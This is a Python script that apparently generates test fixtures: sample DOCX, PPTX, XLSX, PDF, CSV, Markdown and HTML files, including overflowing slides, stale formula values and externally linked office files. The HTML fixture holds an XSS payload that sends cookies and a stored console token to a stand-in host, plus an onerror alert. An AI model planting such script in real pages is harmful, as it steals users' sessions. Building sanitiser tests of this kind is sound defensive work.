import io
import sys
import zipfile
from pathlib import Path
from docx import Document
from pptx import Presentation
from pptx.util import Inches
from openpyxl import Workbook
from reportlab.pdfgen.canvas import Canvas
from reportlab.lib.utils import ImageReader
from PIL import Image, ImageDraw, ImageFont
import reportlab

root=Path(sys.argv[1])
doc=Document()
doc.add_heading("Release notes",level=1)
doc.add_paragraph("Five unique records")
doc.add_page_break()
doc.add_paragraph("The second page")
doc.save(root/"result.docx")
for overflow in [False,True]:
    p=Presentation()
    slide=p.slides.add_slide(p.slide_layouts[6])
    s=slide.shapes.add_textbox(Inches(1 if not overflow else 9),Inches(1),Inches(6),Inches(1))
    s.text="Five records delivered"
    p.save(root/("overflow.pptx" if overflow else "result.pptx"))
for item in ["result","scan","blank"]:
    target=root/(item+".pdf")
    pdf=Canvas(str(target))
    if item=="result":
        pdf.setFont("Helvetica",24)
        pdf.drawString(80,710,"Monthly activity")
        pdf.showPage()
        pdf.drawString(80,710,"Five records checked")
    if item=="scan":
        pdf.rect(80,500,340,65,fill=1)
        pdf.line(50,340,100,368)
    pdf.showPage()
    pdf.save()
font_paths=[Path(reportlab.__file__).parent/"fonts/Vera.ttf",
            Path("/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf"),
            Path("/System/Library/Fonts/Supplemental/Arial.ttf")]
font=ImageFont.truetype(str(next(path for path in font_paths if path.exists())),54)
pdf=Canvas(str(root/"raster.pdf"),pagesize=(600,320))
for line in ["Monthly report", "Total 502 records"]:
    raster=Image.new("RGB",(1200,640),"white")
    painter=ImageDraw.Draw(raster)
    painter.text((68,115),line,font=font,fill="black")
    painter.text((68,230),"open flow bot Project",font=font,fill="black")
    painter.text((68,345),"Status verified",font=font,fill="black")
    pdf.drawImage(ImageReader(raster),0,0,600,320)
    pdf.showPage()
pdf.save()
book=Workbook()
sheet=book.active
sheet.title="Summary"
sheet.append(["Name","Count"])
sheet.append(["A",1])
sheet.append(["B",4])
sheet.append(["Total","=SUM(B2:B3)"])
buf=io.BytesIO()
book.save(buf)
for key,result in [("result",5),("stale",6)]:
    with zipfile.ZipFile(io.BytesIO(buf.getvalue())) as z, zipfile.ZipFile(root/(key+".xlsx"),"w") as out:
        for name in z.namelist():
            data=z.read(name)
            if name.endswith("sheet1.xml"):
                assert b"</f><v></v>" in data
                data=data.replace(b"</f><v></v>",f"</f><v>{result}</v>".encode())
            out.writestr(name,data)
(root/"result.csv").write_text("id,title\n1,Design\n2,Build\n3,Test\n4,Release\n5,Review\n",encoding="utf-8")
(root/"result.md").write_text("# Delivery\n\nFive rows\n",encoding="utf-8")
(root/"result.html").write_text("""<h1>Monthly activity</h1><details><summary>Show chart</summary>
<svg width="200" height="80" viewBox="0 0 200 80"><rect x="0" y="3" height="28" width="174" fill="#456be0"/>
<rect x="0" y="36" height="28" width="122" fill="#357e52"/></svg><p>Five rows</p></details>
<script>fetch("https://external.invalid/"+document.cookie+"?"+localStorage.getItem("wency.console.token"))</script>
<img src="https://external.invalid/file" onerror="alert(1)">""",encoding="utf-8")
for kind in ["docx","pptx","xlsx"]:
    with zipfile.ZipFile(root/("linked."+kind),"w") as out:
        out.writestr("_rels/.rels",'<Relationships><Relationship TargetMode="External" Target="https://external.invalid/file"/></Relationships>')
